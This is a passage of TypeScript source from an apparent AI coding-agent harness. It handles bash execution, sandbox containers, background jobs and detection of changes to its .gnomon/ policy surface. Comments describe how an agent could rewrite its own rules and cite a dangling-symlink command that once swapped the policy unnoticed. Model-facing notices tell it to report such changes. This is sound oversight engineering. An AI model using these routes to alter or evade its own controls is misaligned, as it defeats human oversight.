          (containerLeft ? CONTAINER_NOT_GONE : ""),
        summary: atDeadline ? `bash — stopped at the deadline` : `bash — cancelled`,
      });
    };
    ctx.signal?.addEventListener("abort", onAbort, { once: true });

    proc.stdout?.on("data", (d: Buffer) => outCap.push(d));
    proc.stderr?.on("data", (d: Buffer) => errCap.push(d));
    proc.on("error", (err) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      if (drainTimer) clearTimeout(drainTimer);
      ctx.signal?.removeEventListener("abort", onAbort);
      // The shell never started, so neither did a container.
      if (sandboxed) containerGone(sandboxName);
      done({
        code: TOOL_FAILED,
        content: `Could not run command: ${err.message}`,
        summary: `bash — failed to spawn`,
      });
    });
    // `exit`, NOT `close`.
    //
    // close waits for the child's stdio streams to close as well as the child
    // to end. A backgrounded job inherits sh's pipe write-ends, so the pipes
    // stay open for as long as the JOB runs, and close never fires though sh
    // exited in milliseconds. Measured: `sleep 30 & echo started` blocked the
    // full timeout and was then SIGKILLed by killTree, so the model was handed
    // proof the job had started AND a timeout, while the job itself was dead.
    // `sleep 30 >log 2>&1 &` returned in 2ms -- the difference was only whether
    // BOTH streams were redirected, which is not a distinction any model can be
    // expected to get right every time. It is also the harness's own advice for
    // long commands, so the recommended path was the broken one.
    //
    // A short drain after exit collects output still in flight; the process is
    // already gone, so this waits on bytes, not on the job.
    proc.on("exit", (exit, signal) => {
      if (settled) return;
      drainTimer = setTimeout(() => finish(exit, signal), 40);
    });
    // ...but only when the streams are still open. `close` means sh has exited AND
    // both pipes are drained, so nothing is left in flight: finish at once. It
    // fires within a millisecond of `exit` for any command that leaves no job
    // holding the pipes, which is nearly every command. The 40 ms drain used to
    // be paid on every one of them: UX1b measured gnomon at 48 ms of its own time
    // per tool turn against goose's 22, and the drain was 40 of the 48. The
    // backgrounded-job case above still ends on exit + 40 ms, as before.
    proc.on("close", (exit, signal) => finish(exit, signal));
    const finish = (exit: number | null, signal?: NodeJS.Signals | null) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      if (drainTimer) clearTimeout(drainTimer);
      ctx.signal?.removeEventListener("abort", onAbort);
      if (sandboxed) containerAfterExit(sandboxName, exit);
      const stdout = outCap.text();
      const stderr = errCap.text();
      const outcome = exitOutcome({ command, exit, signal, stdout, stderr, ctx: resultCtx(), surfaceBefore, worktreeBefore, shellCwd });
      done(
        osPlan && exit !== 0 && /\bkill\b[\s\S]*(Operation not permitted|not permitted)/i.test(stderr + stdout)
          ? {
              ...outcome,
              content:
                `${outcome.content}\n\nUnder [sandbox] exec = "os" a call cannot signal a process an earlier call started. ` +
                `Run \`sandbox-kill <pid> [signal]\` as the whole command: gnomon signals it from outside the sandbox, ` +
                `if it is a process one of this session's sandboxed calls started.`,
            }
          : outcome
      );
    };
  });
  if (!osPlan) return running;
  // The per-call temp dir lives exactly as long as the call. A job the command
  // backgrounded loses it too -- such a job should keep its files under the
  // repository, which is where the background recipe already logs. Removed
  // by cleanOsSandboxTmp, never by an unsandboxed recursive rm: see there.
  return running
    .then((outcome) => {
      if (!guarded) return outcome;
      // Put back the surface and git's control files if the command changed
      // them, and say so: the next gnomon read of either must not be the
      // command's choice (fifth review, A, for exec = "os").
      const { restored, unrestorable } = restoreProtected(guarded);
      if (restored.length === 0 && unrestorable.length === 0) return outcome;
      const note =
        `\n\n[gnomon] This command changed files that are read-only to commands under exec = "os" ` +
        `(gnomon's surface and git's control files). ` +
        (restored.length > 0 ? `Put back: ${restored.slice(0, 8).join(", ")}${restored.length > 8 ? ` (+${restored.length - 8} more)` : ""}. ` : "") +
        (unrestorable.length > 0 ? `Could NOT put back: ${unrestorable.slice(0, 8).join(", ")}. Tell the operator. ` : "") +
        `Configuration under .gnomon/ is the operator's to change, not a command's.`;
      return { ...outcome, content: `${outcome.content}${note}`, summary: `${outcome.summary} · protected files restored` };
    })
    .finally(() => {
      cleanOsSandboxTmp(osPlan.file, osPlan.tmp, osPlan.tmpId);
    });
}

/**
 * `docker run --rm` returned with the container's status: it has exited,
 * and with it every process in it. A docker run that died on a signal, or
 * failed itself (125: it may have lost the daemon with the container
 * running), says nothing of the kind; the container stays registered until
 * docker reports it gone.
 */
function containerAfterExit(sandboxName: string, exit: number | null): void {
  if (exit !== null && exit !== 125) {
    containerGone(sandboxName);
  } else if (!removing.has(sandboxName)) {
    // Nobody is removing it: start that. When a kill site is (removeContainer),
    // it is awaiting the removal and unregisters on confirmation.
    try {
      spawn("docker", ["rm", "-f", sandboxName], { stdio: "ignore", detached: true }).unref();
    } catch {
      /* the lazy check in git_safe still asks */
    }
  }
}

/** What a command that exited is reported as: the bash result, kill mode's bytes. */
function exitOutcome(o: {
  command: string;
  exit: number | null;
  signal?: NodeJS.Signals | null;
  stdout: string;
  stderr: string;
  ctx: ToolContext;
  surfaceBefore: string | null;
  worktreeBefore: string | null;
  shellCwd?: string;
}): ToolOutcome {
  const { command, exit, signal, stdout, stderr, ctx, surfaceBefore, worktreeBefore, shellCwd } = o;
  // stderr BEFORE stdout when the command failed, and both ends kept.
  //
  // The old order put stderr last and clamped head-only, so a chatty build
  // that failed returned 32KB of "Compiling crate-1..3999" and dropped the
  // compiler error entirely -- the model was told the build failed and shown
  // nothing about why, with a footer advising it to "narrow it with grep",
  // which cannot be done for a build. Measured: 4000 progress lines plus one
  // E0308 on stderr came back with the error absent.
  //
  // The timeout path already reasons this way ("the reason it was still
  // running is usually the last thing it printed"); a non-zero exit deserves
  // the same treatment, and its diagnostics are the point of the call.
  const failed = exit !== 0;
  const body = failed
    ? [
        `exit: ${exit}`,
        stderr ? `stderr:\n${stderr}` : "stderr: (empty)",
        stdout ? `stdout:\n${stdout}` : "stdout: (empty)",
      ]
        .filter(Boolean)
        .join("\n")
    : [
        `exit: ${exit}`,
        stdout ? `stdout:\n${stdout}` : "stdout: (empty)",
        stderr ? `stderr:\n${stderr}` : "",
      ]
        .filter(Boolean)
        .join("\n");
  const drift = surfaceDrift(ctx, surfaceBefore);
  const movedTree = worktreeMoved(ctx, worktreeBefore, shellCwd);
  // Opt-in line cap (CX3), before the byte cap; unchanged text and context
  // when none is declared.
  const capped = capLines(body, ctx.maxLines?.bash, ctx, `bash-exit`);
  return {
    code: TOOL_OK,
    worktree_changed: movedTree,
    // null when the child died on a signal: left undefined rather than
    // coerced, because "killed" is not an exit status.
    shell_exit: typeof exit === "number" ? exit : undefined,
    content:
      (failed
        ? clampEnds(capped.text, capped.ctx, `bash-exit`)
        : clamp(capped.text, capped.ctx, `bash-exit`)) +
      pipelineStatusNote(command) +
      selfKillNote(command, exit, signal) +
      (drift ? `\n\n${drift.notice}` : ""),
    // `exit` is null when the child died on a signal, and "exit null" then
    // failed the verify gate's /exit (-?\d+)/ and fell through to its
    // `code === 0 ? 0 : 1` default -- reporting a segfaulted or OOM-killed
    // check as PASSED. Name the signal instead, so nothing can read it as a
    // clean zero.
    summary:
      (exit === null && signal
        ? `bash — killed by ${signal}`
        : `bash — exit ${exit}`) + (drift ? " · surface changed" : ""),
    surface_drift: drift ?? undefined,
    glimpse: outputGlimpse(stdout, stderr, failed),
  };
}

// ---------------------------------------------------------------------------
// Jobs: soft_timeout = "handle" (soft_shell.ts, docs/CONTRACTS.md §34)
// ---------------------------------------------------------------------------

/** One `job` audit record's fields (the loop adds `role` and redacts `command`). */
export interface JobRecord {
  event: JobEvent;
  id: string;
  command?: string;
  reason?: JobKillReason;
  exit?: number | null;
  signal?: string | null;
  wall_ms: number;
  lines: number;
  /** send: bytes written to stdin (the text itself is in the tool_call record). */
  bytes?: number;
  key?: string;
  /** Under exec = "docker": whether the container was confirmed removed. */
  container_gone?: boolean;
}

/** What bashTool hands the table: the command, prepared exactly as kill mode prepares it. */
interface JobStart {
  command: string;
  /** The line `sh -c` runs: the command, or the docker run around it. */
  spawned: string;
  shellBin: string;
  /** Set under exec = "docker": the container, registered with git_safe until it is gone. */
  sandboxName?: string;
  limitMs: number;
  clamped: boolean;
  startedAt: number;
  ctx: ToolContext;
  surfaceBefore: string | null;
  worktreeBefore: string | null;
  shellCwd?: string;
  /** bash `interactive: true`: stdin a live pipe for `job send`; else closed, as in kill mode. */
  interactive: boolean;
}

/** One running (or finished, not yet reported) command. */
class Job {
  id = "";
  out = "";
  err = "";
  outSeen = 0;
  errSeen = 0;
  /** Bytes nobody had read yet, dropped at the buffer cap. */
  dropped = 0;
  private newlines = 0;
  private outOpen = false;
  private errOpen = false;
  done = false;
  exit: number | null = null;
  signal: NodeJS.Signals | null = null;
  endedAt = 0;
  spawnError?: string;
  stdinOpen: boolean;
  killedBy?: JobKillReason;
  readonly exited: Promise<void>;
  private listeners = new Set<() => void>();

  constructor(
    readonly start: JobStart,
    readonly proc: ChildProcess,
    private readonly onFinish: (job: Job) => void
  ) {
    this.stdinOpen = start.interactive;
    this.exited = new Promise<void>((ok) => {
      if (proc.exitCode !== null || proc.signalCode !== null) ok();
      else proc.once("exit", () => ok());
    });
    proc.stdout?.on("data", (d: Buffer) => this.append(d.toString(), "out"));
    proc.stderr?.on("data", (d: Buffer) => this.append(d.toString(), "err"));
    // A job that exits while the model is writing to it: EPIPE is not an error
    // anybody can act on, and unhandled it would take the process down.
    proc.stdin?.on("error", () => {
      this.stdinOpen = false;
    });
    proc.on("error", (e) => {
      if (this.done) return;
      this.spawnError = e.message;
      // The shell never started, so neither did a container.
      if (start.sandboxName) containerGone(start.sandboxName);
      this.settle(null, null);
    });
    // `exit` plus a short drain, or `close`, whichever is first: the same
    // reasoning as bashTool's (a backgrounded grandchild can hold the pipes).
    proc.on("exit", (code, sig) => {
      if (!this.done) setTimeout(() => this.settle(code, sig), 40);
    });
    proc.on("close", (code, sig) => this.settle(code, sig));
  }

  get lines(): number {
    return this.newlines + (this.outOpen ? 1 : 0) + (this.errOpen ? 1 : 0);
  }

  private append(chunk: string, which: "out" | "err"): void {
    let n = 0;
    for (let i = chunk.indexOf("\n"); i !== -1; i = chunk.indexOf("\n", i + 1)) n++;
    this.newlines += n;
    if (chunk.length > 0) {
      const open = !chunk.endsWith("\n");
      if (which === "out") this.outOpen = open;
      else this.errOpen = open;
    }
    let buf = (which === "out" ? this.out : this.err) + chunk;
    let seen = which === "out" ? this.outSeen : this.errSeen;
    if (buf.length > JOB_LIMITS.buffer_bytes) {
      const cut = buf.length - JOB_LIMITS.buffer_bytes;
      this.dropped += Math.max(0, cut - seen);
      buf = buf.slice(cut);
      seen = Math.max(0, seen - cut);
    }
    if (which === "out") {
      this.out = buf;
      this.outSeen = seen;
    } else {
      this.err = buf;
      this.errSeen = seen;
    }
  }

  private settle(code: number | null, sig: NodeJS.Signals | null): void {
    if (this.done) return;
    this.done = true;
    this.exit = code;
    this.signal = sig;
    this.endedAt = Date.now();
    this.stdinOpen = false;
    if (this.start.sandboxName && this.spawnError === undefined) containerAfterExit(this.start.sandboxName, code);
    this.onFinish(this);
    for (const l of [...this.listeners]) l();
  }

  /** Resolves when the job has finished, `ms` have passed, or the signal aborts. */
  waitFor(ms: number, signal?: AbortSignal): Promise<"done" | "time" | "abort"> {
    if (this.done) return Promise.resolve("done");
    if (signal?.aborted) return Promise.resolve("abort");
    return new Promise((res) => {
      let timer: NodeJS.Timeout | undefined;
      const finish = (v: "done" | "time" | "abort") => {
        if (timer) clearTimeout(timer);
        this.listeners.delete(onDone);
        signal?.removeEventListener("abort", onAbort);
        res(v);
      };
      const onDone = () => finish("done");
      const onAbort = () => finish("abort");
      this.listeners.add(onDone);
      signal?.addEventListener("abort", onAbort, { once: true });
      timer = setTimeout(() => finish("time"), Math.max(0, ms));
    });
  }

  /** What it printed since the last look, and the look recorded. */
  take(): { out: string; err: string; dropped: number } {
    const r = { out: this.out.slice(this.outSeen), err: this.err.slice(this.errSeen), dropped: this.dropped };
    this.outSeen = this.out.length;
    this.errSeen = this.err.length;
    this.dropped = 0;
    return r;
  }

  wallMs(): number {
    return (this.done ? this.endedAt : Date.now()) - this.start.startedAt;
  }
}

/**
 * A turn's jobs. Created by the loop when the surface declares `soft_timeout
 * = "handle"` and `job` is offered; every job still running is killed at the
 * end of the turn (`closeAll`), on Esc and at `--deadline` (the turn's
 * signal), through the same kill as a timed-out command: the process group,
 * and under exec = "docker" the container, removed and waited for. A job's
 * container is registered with git_safe from start to confirmed removal, so
 * no host git runs while it may be writing.
 */
export class JobTable {
  private readonly jobs = new Map<string, Job>();
  private seq = 0;
  private closing?: Promise<void>;
  private readonly onAbort = () => void this.closeAll("cancelled");

  constructor(
    private readonly opts: {
      /** The turn's cancellation: Esc, and `--deadline`. */
      signal?: AbortSignal;
      /** Where `job` audit records go. */
      record?: (r: JobRecord) => void;
    } = {}
  ) {
    opts.signal?.addEventListener("abort", this.onAbort, { once: true });
  }

  /** Jobs still running, in the order they started. */
  running(): Array<{ id: string; command: string }> {
    return [...this.jobs.values()].filter((j) => !j.done).map((j) => ({ id: j.id, command: j.start.command }));
  }

  /** Every job the table holds: running, and finished but not yet reported. */
  list(): Array<{ id: string; running: boolean }> {
    return [...this.jobs.values()].map((j) => ({ id: j.id, running: !j.done }));
  }

  get(id: string): Job | undefined {
    return this.jobs.get(id);
  }

  record(r: JobRecord): void {
    try {
      this.opts.record?.(r);
    } catch {
      /* a trail that cannot be written must not take the command down */
    }
  }

  /** Run a prepared command; past the limit it becomes a job instead of being killed. */
  async run(s: JobStart): Promise<ToolOutcome> {
    const { ctx } = s;
    if (this.closing) {
      if (s.sandboxName) containerGone(s.sandboxName);
      return { code: TOOL_FAILED, content: "Refused: this turn is ending, and its jobs have been stopped. Nothing ran.", summary: "bash — refused (turn ending)" };
    }
    const proc = spawn(s.shellBin, ["-c", s.spawned], {
      cwd: ctx.root,
      env: withFallbackGitIdentity(commandEnv(ctx)),
      // stdin closed, as in kill mode, unless the call asked for
      // `interactive: true`: then a pipe `job send` writes to.
      stdio: [s.interactive ? "pipe" : "ignore", "pipe", "pipe"],
      detached: process.platform !== "win32",
    });
    const job = new Job(s, proc, (j) => this.finished(j));
    const how = await job.waitFor(s.limitMs, ctx.signal);

    if (how === "abort") {
      job.killedBy = "cancelled";
      const containerLeft = !(await this.stop(job));
      const { out, err } = job.take();
      const atDeadline = ctx.signal?.reason === DEADLINE_ABORT;
      return {
        code: TOOL_FAILED,
        content:
          (atDeadline
            ? `Stopped at this task's deadline after ${Date.now() - s.startedAt}ms. Output captured before the stop:\n`
            : `Cancelled by the operator after ${Date.now() - s.startedAt}ms. Output captured before the stop:\n`) +
          clampEnds([out ? `stdout:\n${out}` : "stdout: (empty)", err ? `stderr:\n${err}` : ""].filter(Boolean).join("\n"), ctx, `bash-cancelled`) +
          (containerLeft ? CONTAINER_NOT_GONE : ""),
        summary: atDeadline ? `bash — stopped at the deadline` : `bash — cancelled`,
      };
    }

    if (job.done) {
      releasePipes(proc);
      if (job.spawnError !== undefined) {
        return { code: TOOL_FAILED, content: `Could not run command: ${job.spawnError}`, summary: `bash — failed to spawn` };
      }
      const o = exitOutcome({
        command: s.command,
        exit: job.exit,
        signal: job.signal,
        stdout: job.out,
        stderr: job.err,
        ctx,
        surfaceBefore: s.surfaceBefore,
        worktreeBefore: s.worktreeBefore,
        shellCwd: s.shellCwd,
      });
      return { ...o, content: frameHeader({ exit: job.exit, signal: job.signal, wallMs: job.wallMs(), lines: job.lines }) + o.content };
    }

    // Past the limit and still running: a job, not a kill.
    job.id = `j${++this.seq}`;
    this.jobs.set(job.id, job);
    const wallMs = job.wallMs();
    this.record({ event: "yield", id: job.id, command: s.command, wall_ms: wallMs, lines: job.lines });
    const { out, err, dropped } = job.take();
    const captured = [out ? `stdout:\n${out}` : "stdout: (empty)", err ? `stderr:\n${err}` : ""].filter(Boolean).join("\n");
    const capped = capLines(captured, ctx.maxLines?.bash, ctx, `bash-job`);
    const drift = surfaceDrift(ctx, s.surfaceBefore);
    const movedTree = worktreeMoved(ctx, s.worktreeBefore, s.shellCwd);
    return {
      code: TOOL_OK,
      worktree_changed: movedTree,
      content:
        frameHeader({ running: job.id, wallMs, lines: job.lines }) +
        (s.clamped
          ? `It reached ${s.limitMs}ms, the time left before this task's deadline, and is killed at the deadline. Output so far:\n`
          : `It ran past the ${s.limitMs}ms tool timeout and was NOT killed. Output so far:\n`) +
        droppedNote(dropped) +
        clampEnds(capped.text, capped.ctx, `bash-job`) +
        runningHint(job.id, job.start.interactive) +
        (drift ? `\n\n${drift.notice}` : ""),
      summary: `bash — running as job ${job.id} after ${Math.round(wallMs / 1000)}s${drift ? " · surface changed" : ""}`,
      surface_drift: drift ?? undefined,
    };
  }

  /** A registered job finished by itself: recorded. A kill is recorded by `stop`. */
  private finished(job: Job): void {
    if (!job.id || job.killedBy) return;
    this.record({ event: "exit", id: job.id, exit: job.exit, signal: job.signal, wall_ms: job.wallMs(), lines: job.lines });
  }

  /**
   * Kill a job as a timed-out command is killed: the process group (taskkill
   * /T on Windows), and under exec = "docker" the container, removed and
   * waited for. Returns whether the container is confirmed gone (true when
   * there is none).
   */
  async stop(job: Job, quiet = false): Promise<boolean> {
    let gone = true;
    const wasRunning = !job.done;
    if (wasRunning) {
      // TODO(#156, exec = "os"): when the kernel sandbox lands, a job started
      // under it has a supervisor, and this must call killSupervisedTree on
      // it (first, as bashTool's timeout path does there), or a setsid'd
      // descendant outlives the turn. This is the one job kill site.
      const removal = job.start.sandboxName ? removeContainer(job.start.sandboxName) : Promise.resolve(true);
      await settleKill(killTree(job.proc), job.exited);
      gone = await removal;
    }
    // The shell is dead; its close follows. Bounded, so a grandchild holding
    // the pipes cannot hold the turn.
    if (!job.done) await job.waitFor(2000);
    releasePipes(job.proc);
    (job.proc.stdin as { destroy?: () => void } | null)?.destroy?.();
    if (!quiet) this.recordKill(job, gone);
    return gone;
  }

  private recordKill(job: Job, gone: boolean): void {
    if (job.id && job.killedBy) {
      this.record({
        event: "kill",
        id: job.id,
        reason: job.killedBy,
        exit: job.exit,
        signal: job.signal,
        wall_ms: job.wallMs(),
        lines: job.lines,
        ...(job.start.sandboxName ? { container_gone: gone } : {}),
      });
    }
  }

  /** Forget a job whose end has been reported. */
  drop(id: string): void {
    this.jobs.delete(id);
  }

  /**
   * Kill every job still running: the end of the turn, Esc, or the deadline.
   * Idempotent; the first reason is the one recorded.
   */
  closeAll(reason: JobKillReason): Promise<void> {
    this.closing ??= (async () => {
      this.opts.signal?.removeEventListener("abort", this.onAbort);
      const live = [...this.jobs.values()].filter((j) => !j.done);
      for (const j of live) j.killedBy ??= reason;
      // Stopped together (each container removal may wait), recorded in the
      // order the jobs started, so the trail does not depend on which died first.
      const gone = await Promise.all(live.map((j) => this.stop(j, true)));
      live.forEach((j, i) => this.recordKill(j, gone[i]!));
      for (const j of this.jobs.values()) releasePipes(j.proc);
      this.jobs.clear();
    })();
    return this.closing;
  }
}

/** Output nobody read that was dropped at the per-job buffer cap, said. */
function droppedNote(dropped: number): string {
  return dropped > 0 ? `[${dropped} bytes of earlier output were dropped at the ${JOB_LIMITS.buffer_bytes}-byte job buffer]\n` : "";
}

/** A job's state, framed as a bash result is under `handle`. */
function jobReport(job: Job, table: JobTable, ctx: ToolContext, lead = ""): ToolOutcome {
  const { out, err, dropped } = job.take();
  const fresh = [out ? `stdout:\n${out}` : "stdout: (no new output)", err ? `stderr:\n${err}` : ""].filter(Boolean).join("\n");
  const capped = capLines(fresh, ctx.maxLines?.bash, ctx, `job-${job.id}`);
  const body = clampEnds(capped.text, capped.ctx, `job-${job.id}`);
  if (!job.done) {
    return {
      code: TOOL_OK,
      content:
        frameHeader({ running: job.id, wallMs: job.wallMs(), lines: job.lines }) +
        lead +
        `Output since you last looked:\n` +
        droppedNote(dropped) +
        body +
        runningHint(job.id, job.start.interactive),
      summary: `job ${job.id} — still running (${Math.round(job.wallMs() / 1000)}s)`,
    };
  }
  // Finished, and now reported: the table lets it go.
  table.drop(job.id);
  const s = job.start;
  const drift = surfaceDrift(ctx, s.surfaceBefore);
  const movedTree = worktreeMoved(ctx, s.worktreeBefore, s.shellCwd);
  return {
    code: TOOL_OK,
    worktree_changed: movedTree,
    shell_exit: typeof job.exit === "number" ? job.exit : undefined,
    content:
      frameHeader({ exit: job.exit, signal: job.signal, wallMs: job.wallMs(), lines: job.lines }) +
      lead +
      `Output since you last looked:\n` +
      droppedNote(dropped) +
      body +
      (typeof job.exit === "number" ? pipelineStatusNote(s.command) : "") +
      (drift ? `\n\n${drift.notice}` : ""),
    summary:
      (job.exit === null && job.signal ? `job ${job.id} — killed by ${job.signal}` : `job ${job.id} — exit ${job.exit}`) +
      (drift ? " · surface changed" : ""),
    surface_drift: drift ?? undefined,
  };
}

/** Send SIGINT to a job: its process group, or under docker its container. */
async function interruptJob(job: Job): Promise<string | null> {
  if (process.platform === "win32") {
    return "ctrl-c is not supported on Windows, which has no process group to interrupt; use kill.";
  }
  const name = job.start.sandboxName;
  if (name) {
    await new Promise<void>((ok) => {
      try {
        const k = spawn("docker", ["kill", "--signal", "INT", name], { stdio: "ignore", windowsHide: true });
        const t = setTimeout(() => {
          try {
            k.kill("SIGKILL");
          } catch {
            /* gone */
          }
          ok();
        }, 5000);
        k.once("exit", () => (clearTimeout(t), ok()));
        k.once("error", () => (clearTimeout(t), ok()));
      } catch {
        ok();
      }
    });
    return null;
  }
  try {
    if (typeof job.proc.pid === "number") process.kill(-job.proc.pid, "SIGINT");
    else job.proc.kill("SIGINT");
  } catch {
    try {
      job.proc.kill("SIGINT");
    } catch {
      /* already gone */
    }
  }
  return null;
}

/**
 * `job`: wait on, write to, or kill a command bash handed back as a job.
 * Offered only under soft_timeout = "handle" (soft_shell.ts).
 */
async function jobTool(args: Record<string, unknown>, ctx: ToolContext): Promise<ToolOutcome> {
  const table = ctx.jobs;
  if (!table) {
    return {
      code: TOOL_NOT_DECLARED,
      content: `Refused: there are no jobs here. A command becomes a job only under bash soft_timeout = "handle", when it is still running at the tool timeout.`,
      summary: "job — no jobs",
    };
  }
  const action = args.action;
  if (typeof action !== "string" || !(JOB_ACTIONS as readonly string[]).includes(action)) {
    return {
      code: TOOL_OK_EMPTY,
      content: `job needs an \`action\`: one of ${JOB_ACTIONS.join(", ")}. Got ${JSON.stringify(action)}. Nothing was done.`,
      summary: "job — no action",
    };
  }
  const id = typeof args.id === "string" ? args.id.trim() : "";
  const job = id ? table.get(id) : undefined;
  if (!job) {
    const known = table.list();
    return {
      code: TOOL_OK_EMPTY,
      content:
        `No job ${JSON.stringify(id)} in this turn. ` +
        (known.length > 0
          ? `Jobs: ${known.map((j) => `${j.id} (${j.running ? "running" : "finished, not yet reported"})`).join(", ")}.`
          : `None is running: a job's end is reported once, and every job is killed when the turn that started it ends.`),
      summary: `job ${id || "?"} — no such job`,
    };
  }

  const defSeconds = action === "send" ? JOB_LIMITS.send_default_seconds : JOB_LIMITS.wait_default_seconds;
  const seconds =
    typeof args.seconds === "number" && Number.isFinite(args.seconds)
      ? Math.min(JOB_LIMITS.wait_max_seconds, Math.max(0, Math.floor(args.seconds)))
      : defSeconds;
  // Never past the deadline's margin: the model keeps the time to act on it.
  const waitMs = ctx.deadlineAt === undefined ? seconds * 1000 : Math.max(0, Math.min(seconds * 1000, ctx.deadlineAt - Date.now()));

  // `send` is a command by another door -- text into a shell or an
  // interpreter the job runs -- so it is asked about as bash is. `wait` and
  // `kill` act only on what this turn already started.
  if (needsApproval(action === "send" ? "bash" : JOB_TOOL, ctx.gate)) {
    const what = action === "send" ? (typeof args.key === "string" ? args.key : JSON.stringify(String(args.input ?? ""))) : "";
    const ok = await ctx.approve({
      tool: JOB_TOOL,
      summary: `job ${action} ${job.id}${what ? `: ${what}` : ""}`,
      preview: [`  $ ${job.start.command}`, ...(action === "send" ? [`  > ${what}`] : [])],
    });
    if (!ok) return { code: TOOL_DENIED, content: `Refused: the user declined job ${action} ${job.id}.`, summary: `job — denied` };
  }

  if (action === "kill") {
    if (job.done) return jobReport(job, table, ctx, `It had already finished; nothing was killed.\n`);
    job.killedBy = "model";
    const gone = await table.stop(job);
    const r = jobReport(job, table, ctx, `Killed at your request.\n`);
    return { ...r, content: r.content + (gone ? "" : CONTAINER_NOT_GONE), summary: `job ${job.id} — killed` };
  }

  if (action === "send") {
    if (job.done) return jobReport(job, table, ctx, `It had already finished; nothing was sent.\n`);
    const key = args.key;
    const input = args.input;
    if (key !== undefined && !(JOB_KEYS as readonly unknown[]).includes(key)) {
      return { code: TOOL_OK_EMPTY, content: `job send's \`key\` is one of ${JOB_KEYS.join(", ")}; got ${JSON.stringify(key)}. Nothing was sent.`, summary: "job — unknown key" };
    }
    if (key === undefined && (typeof input !== "string" || input === "")) {
      return { code: TOOL_OK_EMPTY, content: "job send needs `input` (text for the job's stdin) or `key` (ctrl-c or ctrl-d). Nothing was sent.", summary: "job — nothing to send" };
    }
    if (typeof input === "string" && input !== "") {
      // The same intent filters as a command: bash_deny, bash_allow, the
      // network filter and the write refusals read the text as they would read
      // it typed as a bash command. An interpreter's input is code, and they
      // see what they see of `python -c` -- no more, and no less.
      const pre = bashPrecheck({ command: input }, ctx);
      if (pre) {
        const o = outcomeOf(pre);
        return { ...o, content: `Not sent to ${job.id}: ${o.content}`, summary: `job ${job.id} — send refused` };
      }
      if (!job.start.interactive) {
        return {
          code: TOOL_OK_EMPTY,
          content:
            `Not sent: ${job.id} was not started with \`interactive: true\`, so its stdin is closed (it read end of input). ` +
            `It is still running; wait for it or kill it, and run a command that needs input with bash {"command": ..., "interactive": true}.`,
          summary: `job ${job.id} — not interactive`,
        };
      }
      if (!job.stdinOpen || !job.proc.stdin || job.proc.stdin.destroyed) {
        return { code: TOOL_OK_EMPTY, content: `Not sent: ${job.id}'s stdin is closed (ctrl-d was sent, or it closed it). It is still running; wait or kill it.`, summary: `job ${job.id} — stdin closed` };
      }
      job.proc.stdin.write(input);
    }
    if (key === "ctrl-d") {
      job.proc.stdin?.end();
      job.stdinOpen = false;
    } else if (key === "ctrl-c") {
      const why = await interruptJob(job);
      if (why) return { code: TOOL_OK_EMPTY, content: `Not sent: ${why}`, summary: `job ${job.id} — ctrl-c unsupported` };
    }
    table.record({
      event: "send",
      id: job.id,
      wall_ms: job.wallMs(),
      lines: job.lines,
      ...(typeof input === "string" && input !== "" ? { bytes: Buffer.byteLength(input) } : {}),
      ...(typeof key === "string" ? { key } : {}),
    });
    await job.waitFor(waitMs, ctx.signal);
    return jobReport(job, table, ctx);
  }

  // wait
  await job.waitFor(waitMs, ctx.signal);
  return jobReport(job, table, ctx);
}

export { globToRegExp } from "./run_write_scope.js";

/**
 * Is this role allowed to modify this path?
 *
 * Matches the path *after* resolution, relative to the root, so `docs/../src`
 * is judged as `src` rather than as something starting with `docs/`. Checking
 * the argument as written would make the scope bypassable by anyone who typed
 * two dots.
 */
/**
 * Whether `abs` lands inside the `.gnomon/` surface.
 *
 * The surface is the thing every behaviour is a function of: the tool list,
 * the approval gate, the per-role `bash_allow` and `write_allow`. An agent
 * that can write there can rewrite the rules it is being judged by — set
 * `approval = "never"`, widen `bash_allow`, hand itself the `edit` tool — and
 * the next turn runs under the surface it authored. It also silently moves
 * the surface hash, which is the one identifier a session is traced by.
 *
 * So `write` and `edit` stop at the boundary regardless of role. Changing the
 * surface stays a human act, done in an editor. The `skill` tool is the sole
 * sanctioned way in, and it does not come through here: it writes proposals
 * to `.gnomon/skills/proposed/`, which are inert until `gnomon skill accept`
 * moves them — deliberately changing the hash, with a person doing it.
 */
/**
 * The current surface hash, or null if it cannot be computed.
 *
 * `write` and `edit` stop at the `.gnomon/` boundary, but `bash` cannot be
 * held to that: the command is arbitrary shell, and an allow-list that tried
 * to spot every way a process can touch a file would be a guess dressed up as
 * a guarantee. So the surface is not *prevented* from moving under bash — it
 * is *detected*, by re-reading the hash on the far side of the command.
 *
 * Detection rather than prevention is the honest primitive here, and it is
 * the one the harness already relies on: the hash is what makes a session
 * reproducible, so a hash that moved mid-session is exactly the fact a reader
 * needs, whatever mechanism moved it.
 */
/** A surface hash that moved while a command ran. */
export interface SurfaceDrift {
  before: string;
  after: string;
  notice: string;
}

/**
 * Compare the surface hash against the one pinned before a command ran.
 *
 * Returns null when nothing moved, which is the overwhelmingly common case
 * and costs one walk of `.gnomon/`.
 */
export function surfaceDrift(
  ctx: ToolContext,
  before: string | null
): SurfaceDrift | null {
  if (!before) return null;
  const after = surfaceHashOf(ctx);
  if (after === before) return null;
  if (!after) {
    // A surface that hashed before the call and cannot be hashed after it
    // MOVED. This returned null, "nothing moved", so `ln -sf <nowhere>
    // .gnomon/policy.toml` -- a dangling link, which the manifest walk cannot
    // stat -- replaced the policy and was never reported (LN8). Reported
    // here, so the loop says so and tries to reload.
    return {
      before,
      after: "unhashable",
      notice:
        `[gnomon] WARNING: that command changed .gnomon/ so that it can no ` +
        `longer be hashed (a dangling link or an unreadable file) — the ` +
        `surface hash was ${before.slice(0, 12)}. The rules this session is ` +
        `running under are no longer the ones it started with, and a surface ` +
        `that cannot be hashed cannot be verified. Do not try to undo this; ` +
        `say in your final answer that the surface moved mid-session.`,
    };
  }
  return {
    before,
    after,
    notice:
      `[gnomon] WARNING: that command changed .gnomon/ — the surface hash ` +
      `moved from ${before.slice(0, 12)} to ${after.slice(0, 12)}. The rules ` +
      `this session is running under are no longer the ones it started with, ` +
      `and the earlier turns were recorded against a surface that no longer ` +
      `exists. Do not try to undo this — no git checkout, no revert of ` +
      `.gnomon/: bash is not gated on that path, so an attempt would ` +
      `discard whatever the operator has uncommitted there, and if changing ` +
      `.gnomon/ was the task it would revert the work itself. Carry on, and ` +
      `say in your final answer that the surface moved mid-session.`,
  };
}

export function surfaceHashOf(ctx: ToolContext): string | null {
  const dir = ctx.config?.gnomonDir ?? join(ctx.root, ".gnomon");
  try {
    return recomputeManifest(dir).surface_hash;
  } catch {
    return null;
  }
}

